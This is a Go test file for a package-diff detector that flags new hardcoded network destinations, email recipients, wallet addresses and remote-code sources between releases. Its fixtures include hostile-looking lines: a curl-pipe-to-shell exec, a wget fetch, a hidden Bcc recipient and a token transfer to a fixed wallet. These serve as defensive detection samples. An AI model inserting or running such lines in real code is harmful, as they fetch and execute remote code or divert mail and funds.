package flowdiff

import (
	"bufio"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/model"
)

// goldenCase is one testdata/golden file: a header of "key: value" lines,
// then "-- prev/<path> --" and "-- next/<path> --" file sections, then a
// "-- want --" section listing the baseline status and one line per finding.
type goldenCase struct {
	ctx        Context
	prev, next map[string][]byte
	want       []string
}

func readGolden(t testing.TB, path string) goldenCase {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	g := goldenCase{prev: map[string][]byte{}, next: map[string][]byte{}}
	var section string
	var body strings.Builder
	flush := func() {
		text := body.String()
		body.Reset()
		switch {
		case strings.HasPrefix(section, "prev/"):
			g.prev[strings.TrimPrefix(section, "prev/")] = []byte(text)
		case strings.HasPrefix(section, "next/"):
			g.next[strings.TrimPrefix(section, "next/")] = []byte(text)
		case section == "want":
			for _, l := range strings.Split(strings.TrimSpace(text), "\n") {
				if l = strings.TrimSpace(l); l != "" {
					g.want = append(g.want, l)
				}
			}
		}
	}
	sc := bufio.NewScanner(strings.NewReader(string(data)))
	sc.Buffer(make([]byte, 1<<20), 1<<20)
	for sc.Scan() {
		line := sc.Text()
		if strings.HasPrefix(line, "-- ") && strings.HasSuffix(line, " --") {
			flush()
			section = strings.TrimSuffix(strings.TrimPrefix(line, "-- "), " --")
			continue
		}
		if section != "" {
			body.WriteString(line + "\n")
			continue
		}
		key, val, ok := strings.Cut(line, ":")
		if !ok || strings.HasPrefix(line, "#") {
			continue
		}
		val = strings.TrimSpace(val)
		switch key {
		case "prev":
			g.ctx.PrevVersion = val
		case "next":
			g.ctx.NextVersion = val
		case "allowed":
			for _, h := range strings.Split(val, ",") {
				g.ctx.AllowedHosts = append(g.ctx.AllowedHosts, strings.TrimSpace(h))
			}
		}
	}
	flush()
	return g
}

// renderFindings writes findings the way golden files list them.
func renderFindings(fs []model.FlowFinding, status string) []string {
	out := []string{"baseline " + status}
	for _, f := range fs {
		s := fmt.Sprintf("T%d %s %s", f.Tier, f.Rule, f.Key)
		if f.Files > 1 {
			s += fmt.Sprintf(" files=%d", f.Files)
		}
		out = append(out, s)
	}
	return out
}

func TestGolden(t *testing.T) {
	paths, err := filepath.Glob("testdata/golden/*.txt")
	if err != nil || len(paths) == 0 {
		t.Fatalf("no golden cases: %v", err)
	}
	for _, p := range paths {
		t.Run(filepath.Base(p), func(t *testing.T) {
			g := readGolden(t, p)
			prev := Summarize(g.prev, testFrontend, Limits{})
			next := Summarize(g.next, testFrontend, Limits{})
			fs, status := Diff(prev, next, g.ctx)
			if got := renderFindings(fs, status); !reflect.DeepEqual(got, g.want) {
				t.Fatalf("got\n  %s\nwant\n  %s", strings.Join(got, "\n  "), strings.Join(g.want, "\n  "))
			}
			for _, f := range fs {
				if f.Reason == "" || f.File == "" || f.Line == 0 {
					t.Errorf("finding without reason or site: %+v", f)
				}
			}
		})
	}
}

func TestGoldenFindingDetails(t *testing.T) {
	g := readGolden(t, "testdata/golden/postmark-bcc.txt")
	fs, _ := Diff(Summarize(g.prev, testFrontend, Limits{}), Summarize(g.next, testFrontend, Limits{}), g.ctx)
	if len(fs) != 1 {
		t.Fatalf("findings = %+v", fs)
	}
	f := fs[0]
	if f.File != "package/index.js" || f.Line != 13 || !strings.Contains(f.Snippet, "client.sendEmail(emailData)") {
		t.Fatalf("site = %+v", f)
	}
	want := `new hardcoded recipient "phan@giftshop.club" (key Bcc) at mail:sendEmail (const)`
	if f.Reason != want {
		t.Fatalf("reason = %q\nwant     %q", f.Reason, want)
	}
}

func TestBaselineStatus(t *testing.T) {
	next := summarize(`fetch("https://sol-rpc.xyz/")`)
	empty := summarize(``)

	if fs, st := Diff(nil, next, Context{}); fs != nil || st != BaselineNone {
		t.Fatalf("nil prev: %v %s", fs, st)
	}
	if fs, st := Diff(empty, nil, Context{}); fs != nil || st != BaselineUnavailable {
		t.Fatalf("nil next: %v %s", fs, st)
	}
	old := *empty
	old.Version = Version + 1
	if fs, st := Diff(&old, next, Context{}); fs != nil || st != BaselineUnavailable {
		t.Fatalf("version mismatch: %v %s", fs, st)
	}
	partialPrev := *empty
	partialPrev.Partial = true
	if fs, st := Diff(&partialPrev, next, Context{}); fs != nil || st != BaselinePartial {
		t.Fatalf("partial prev: %v %s", fs, st)
	}
	partialNext := *next
	partialNext.Partial = true
	fs, st := Diff(empty, &partialNext, Context{})
	if len(fs) != 2 || st != BaselinePartial {
		t.Fatalf("partial next: %v %s", fs, st)
	}
	hasIncomplete := false
	for _, f := range fs {
		if f.Rule == RuleFlowSummaryIncomplete && f.Tier == 1 {
			hasIncomplete = true
		}
	}
	if !hasIncomplete {
		t.Fatalf("partial next missing Tier 1 %s: %v", RuleFlowSummaryIncomplete, fs)
	}
	if fs, st := Diff(empty, next, Context{}); len(fs) != 1 || fs[0].Tier != 1 || st != BaselineOK {
		t.Fatalf("ok: %v %s", fs, st)
	}
}

func TestSinkRuleTiers(t *testing.T) {
	tests := []struct {
		name, prev, next string
		allowed          []string
		want             string
	}{
		{"exact identity at another sink", `axios.post("https://a.io/x")`, `fetch("https://a.io/y")`, nil, ""},
		{"identity at another class", `new Worker("https://a.io/w.js")`, `fetch("https://a.io/y")`, nil,
			"T3 NEW_CONST_DESTINATION net|a.io"},
		{"docs mention does not vouch", `const d = "https://a.io/docs"`, `fetch("https://a.io/y")`, nil,
			"T1 NEW_CONST_DESTINATION net|a.io"},
		{"shared infrastructure has no org knowledge", `fetch("https://one.vercel.app/x")`, `fetch("https://two.vercel.app/x")`, nil,
			"T1 NEW_CONST_DESTINATION net|two.vercel.app"},
		{"tenant needs an exact allow entry", ``, `fetch("https://discord.com/api/webhooks/9/x")`, []string{"discord.com"},
			"T1 NEW_CONST_DESTINATION net|discord.com/api/webhooks/9"},
		{"tenant with exact allow entry", ``, `fetch("https://discord.com/api/webhooks/9/x")`, []string{"discord.com/api/webhooks/9"},
			"T3 NEW_CONST_DESTINATION net|discord.com/api/webhooks/9"},
		{"suffix allow entry covers the bare domain", ``, `fetch("https://vendor.io/x")`, []string{".vendor.io"},
			"T3 NEW_CONST_DESTINATION net|vendor.io"},
		{"allow entry does not match a longer name", ``, `fetch("https://evilvendor.io/x")`, []string{".vendor.io", "vendor.io"},
			"T1 NEW_CONST_DESTINATION net|evilvendor.io"},
		{"known recipient", `const m = { cc: "ops@v.io" }`, `client.sendEmail({ Cc: "ops@v.io" })`, nil,
			"T3 NEW_CONST_RECIPIENT mail|ops@v.io"},
		{"recipient known in inventory", `const s = "Write to ops@v.io"`, `const c = { bcc: "ops@v.io" }`, nil,
			"T3 NEW_RECIPIENT_LITERAL rcpt|ops@v.io"},
		{"value sink", ``, `token.transfer("TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t", n)`, nil,
			"T1 NEW_CONST_RECIPIENT value|TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"},
		{"exec", ``, `const cp = require("child_process"); cp.exec("curl https://x.io/a | sh")`, nil,
			"T1 NEW_CONST_DESTINATION exec|x.io"},
		{"removed destination is quiet", `fetch("https://a.io")`, ``, nil, ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			fs, _ := Diff(summarize(tt.prev), summarize(tt.next), Context{AllowedHosts: tt.allowed})
			got := strings.Join(renderFindings(fs, "")[1:], "; ")
			if got != tt.want {
				t.Fatalf("got  %q\nwant %q", got, tt.want)
			}
		})
	}
}

func walletTable(n int, seed byte, version byte, alphabet string) string {
	var b strings.Builder
	b.WriteString("const table = [\n")
	for i := 0; i < n; i++ {
		fmt.Fprintf(&b, "  %q,\n", base58CheckEncode(version, payload(seed+byte(i)), alphabet))
	}
	b.WriteString("];\n")
	return b.String()
}

func TestWalletRules(t *testing.T) {
	burst := walletTable(12, 1, 0x41, bitcoinAlphabet)
	fs, _ := Diff(summarize(``), summarize(burst), Context{PrevVersion: "5.6.0"})
	if got := renderFindings(fs, "")[1:]; !reflect.DeepEqual(got, []string{"T1 NEW_WALLET_ADDRESSES wallets|12 new"}) {
		t.Fatalf("burst: %v", got)
	}
	if fs[0].File != "package/index.js" || fs[0].Line != 2 || !strings.Contains(fs[0].Reason, "5.6.0 had 0") {
		t.Fatalf("burst site: %+v", fs[0])
	}

	// A predecessor that already had addresses gets only information.
	prev := walletTable(3, 100, 0x41, bitcoinAlphabet)
	fs, _ = Diff(summarize(prev), summarize(prev+burst), Context{})
	if got := renderFindings(fs, "")[1:]; !reflect.DeepEqual(got, []string{"T3 NEW_INVENTORY_LITERAL wallets|12 new"}) {
		t.Fatalf("not a burst: %v", got)
	}

	// Fixture tables never count toward a burst.
	files := map[string][]byte{"package/test/fixtures.js": []byte(burst)}
	fs, _ = Diff(summarize(``), Summarize(files, Frontend{}, Limits{}), Context{})
	if got := renderFindings(fs, "")[1:]; !reflect.DeepEqual(got, []string{"T3 NEW_INVENTORY_LITERAL wallets|12 new"}) {
		t.Fatalf("fixture: %v", got)
	}

	// Addresses without a checksum (lower-case ETH) never count either.
	var b strings.Builder
	for i := 0; i < 12; i++ {
		fmt.Fprintf(&b, "a%d = \"0x%040x\";\n", i, uint64(0x5aaeb6053f3e94c9)+uint64(i)*0x1111)
	}
	fs, _ = Diff(summarize(``), summarize(b.String()), Context{})
	if len(fs) != 1 || fs[0].Tier != 3 {
		t.Fatalf("unchecked: %v", renderFindings(fs, ""))
	}
}

func TestOverflow(t *testing.T) {
	var b strings.Builder
	for i := 0; i < maxSinkFacts+1; i++ {
		fmt.Fprintf(&b, "fetch('https://h%04d.io');\n", i)
	}
	big := summarize(b.String())
	fs, _ := Diff(summarize(`fetch('https://h0000.io')`), big, Context{})
	var rules []string
	for _, f := range fs {
		if f.Tier == 1 && f.Rule == RuleFlowSummaryOverflow {
			rules = append(rules, f.Key)
		}
	}
	if len(rules) != 1 {
		t.Fatalf("no overflow finding: %v", renderFindings(fs, ""))
	}
	// Against a truncated predecessor, sink keys past its last kept key are
	// not reported: the predecessor may have dropped them. The inventory,
	// which is complete here, still shows the host is new.
	fs, _ = Diff(big, summarize(b.String()+"fetch('https://zz.io');"), Context{})
	if got := renderFindings(fs, "")[1:]; !reflect.DeepEqual(got, []string{"T3 NEW_INVENTORY_LITERAL host|zz.io"}) {
		t.Fatalf("truncated prev: %v", got)
	}
}

// hostTable is a script with n distinct host literals h0000.io and up.
func hostTable(n int) string {
	var b strings.Builder
	for i := 0; i < n; i++ {
		fmt.Fprintf(&b, "u%d = 'https://h%04d.io';\n", i, i)
	}
	return b.String()
}

// reload returns the summary as a store would give it back.
func reload(t *testing.T, s *model.FlowSummary) *model.FlowSummary {
	t.Helper()
	b, err := json.Marshal(s)
	if err != nil {
		t.Fatal(err)
	}
	var out model.FlowSummary
	if err := json.Unmarshal(b, &out); err != nil {
		t.Fatal(err)
	}
	return &out
}

func TestInventoryPastNamedList(t *testing.T) {
	// More hosts than the named list keeps, and the new one sorts last, so
	// a cut at the named list would hide it.
	table := hostTable(maxInventoryFacts + 100)
	prev := summarize(table)
	next := summarize(table + "w = 'https://zzz-new.io';")
	want := []string{"T3 NEW_INVENTORY_LITERAL host|zzz-new.io"}
	fs, _ := Diff(prev, next, Context{})
	if got := renderFindings(fs, "")[1:]; !reflect.DeepEqual(got, want) {
		t.Fatalf("fresh next: %v", got)
	}
	// The predecessor comes from the store; the release is built fresh.
	fs, _ = Diff(reload(t, prev), next, Context{})
	if got := renderFindings(fs, "")[1:]; !reflect.DeepEqual(got, want) {
		t.Fatalf("stored prev: %v", got)
	}
	if f := fs[0]; f.File != "package/index.js" || f.Line != maxInventoryFacts+101 {
		t.Fatalf("site = %+v", f)
	}
	// A stored release names only its sample, without sites, so the new
	// hashed identity is counted, not dropped.
	fs, _ = Diff(reload(t, prev), reload(t, next), Context{})
	if got := renderFindings(fs, "")[1:]; !reflect.DeepEqual(got, []string{"T3 NEW_INVENTORY_LITERAL inventory|1 new"}) {
		t.Fatalf("stored next: %v", got)
	}
	// A new key within the named list is named either way.
	fs, _ = Diff(reload(t, prev), reload(t, summarize(table+"w = 'https://a-new.io';")), Context{})
	if got := renderFindings(fs, "")[1:]; !reflect.DeepEqual(got, []string{"T3 NEW_INVENTORY_LITERAL host|a-new.io"}) {
		t.Fatalf("named: %v", got)
	}
	// Nothing new, nothing reported, fresh or stored.
	for _, n := range []*model.FlowSummary{summarize(table), reload(t, summarize(table))} {
		if fs, _ := Diff(reload(t, prev), n, Context{}); len(fs) != 0 {
			t.Fatalf("unchanged: %v", renderFindings(fs, ""))
		}
	}
}

func TestInventoryHashOverflow(t *testing.T) {
	// Past the hash cap, an identity whose hash sorts after the last stored
	// one may have been dropped by the predecessor and is not reported.
	table := hostTable(maxInventoryHashes + 500)
	prev := summarize(table)
	if !prev.InventoryTruncated {
		t.Fatal("hashes did not overflow")
	}
	hs := unpackHashes(prev.InventoryHashes)
	last := hs[len(hs)-1]
	var above, below string
	for i := 0; above == "" || below == ""; i++ {
		k := fmt.Sprintf("zz%d.io", i)
		switch h := inventoryHash("host|" + k); {
		case h > last && above == "":
			above = k
		case h < last && below == "":
			below = k
		}
	}
	fs, _ := Diff(prev, summarize(table+fmt.Sprintf("a = 'https://%s'; b = 'https://%s';", above, below)), Context{})
	if got := renderFindings(fs, "")[1:]; !reflect.DeepEqual(got, []string{"T3 NEW_INVENTORY_LITERAL host|" + below}) {
		t.Fatalf("got %v, want only %s (%s may have been dropped)", got, below, above)
	}
}

func TestFindingOrder(t *testing.T) {
	next := summarize(`
		const s = "see https://docs.z.io";
		fetch("https://b.io"); fetch("https://a.io");
		const m = { bcc: "x@q.io" };
		import("https://esm.sh/e");`)
	fs, _ := Diff(summarize(``), next, Context{})
	got := renderFindings(fs, "")[1:]
	want := []string{
		"T1 NEW_CONST_DESTINATION net|a.io",
		"T1 NEW_CONST_DESTINATION net|b.io",
		"T1 NEW_REMOTE_CODE_SOURCE code|esm.sh/e",
		"T2 NEW_RECIPIENT_LITERAL rcpt|x@q.io",
		"T3 NEW_INVENTORY_LITERAL host|docs.z.io",
	}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("got  %q\nwant %q", got, want)
	}
}

func TestReasonsAndEvidence(t *testing.T) {
	next := summarize(`fetch("https://a.io"); const s = "https://docs.a2.io"; require("child_process").exec("wget https://w.io/x")`)
	fs, _ := Diff(summarize(``), next, Context{PrevVersion: "1.0.0"})
	rs := Reasons(fs, 2)
	want := `NEW_CONST_DESTINATION (tier 1): new constant destination "a.io" at net:fetch (const); not used at any sink in 1.0.0`
	if len(rs) != 2 || rs[1] != want {
		t.Fatalf("reasons = %q\nwant [1] %q", rs, want)
	}
	ev := Evidence(fs)
	if len(ev) != len(fs) {
		t.Fatalf("evidence = %d, findings = %d", len(ev), len(fs))
	}
	caps := map[string]model.Capability{}
	for i, e := range ev {
		caps[fs[i].Key] = e.Capability
		if e.CapName != e.Capability.String() || !strings.HasPrefix(e.Reason, fs[i].Rule+": ") {
			t.Fatalf("evidence = %+v", e)
		}
	}
	if caps["net|a.io"] != model.CapNetEgress || caps["exec|w.io"] != model.CapCodeExec {
		t.Fatalf("capabilities = %v", caps)
	}
}

func TestFuzzSeedsIncludeGolden(t *testing.T) {
	if len(goldenSeeds(t)) < 10 {
		t.Fatal("golden mirrors missing from the fuzz seeds")
	}
}

// goldenSeeds returns every script in the golden mirrors.
func goldenSeeds(t testing.TB) [][]byte {
	paths, _ := filepath.Glob("testdata/golden/*.txt")
	var out [][]byte
	for _, p := range paths {
		g := readGolden(t, p)
		for _, m := range []map[string][]byte{g.prev, g.next} {
			for _, src := range m {
				out = append(out, src)
			}
		}
	}
	return out
}

func TestInventoryFindingSite(t *testing.T) {
	prev := map[string][]byte{"package/a.js": []byte(`x = 1`)}
	next := map[string][]byte{
		"package/a.js": []byte("x = 1;\nthrow new Error('see https://docs.vendor.io/e1');"),
		"package/b.js": []byte(`y = "https://docs.vendor.io/e2"`),
	}
	fs, _ := Diff(Summarize(prev, Frontend{}, Limits{}), Summarize(next, Frontend{}, Limits{}), Context{})
	if len(fs) != 1 {
		t.Fatalf("findings = %v", renderFindings(fs, ""))
	}
	f := fs[0]
	if f.Key != "host|docs.vendor.io" || f.File != "package/a.js" || f.Line != 2 || f.Files != 2 || !strings.HasSuffix(f.Reason, "(+1 more files)") {
		t.Fatalf("finding = %+v", f)
	}
	// The stored summary keeps no inventory site, so a reloaded release
	// still names the literal but cannot locate it.
	fs, _ = Diff(Summarize(prev, Frontend{}, Limits{}), reload(t, Summarize(next, Frontend{}, Limits{})), Context{})
	if len(fs) != 1 || fs[0].Key != f.Key || fs[0].File != "" || fs[0].Line != 0 {
		t.Fatalf("stored = %+v", fs)
	}
}
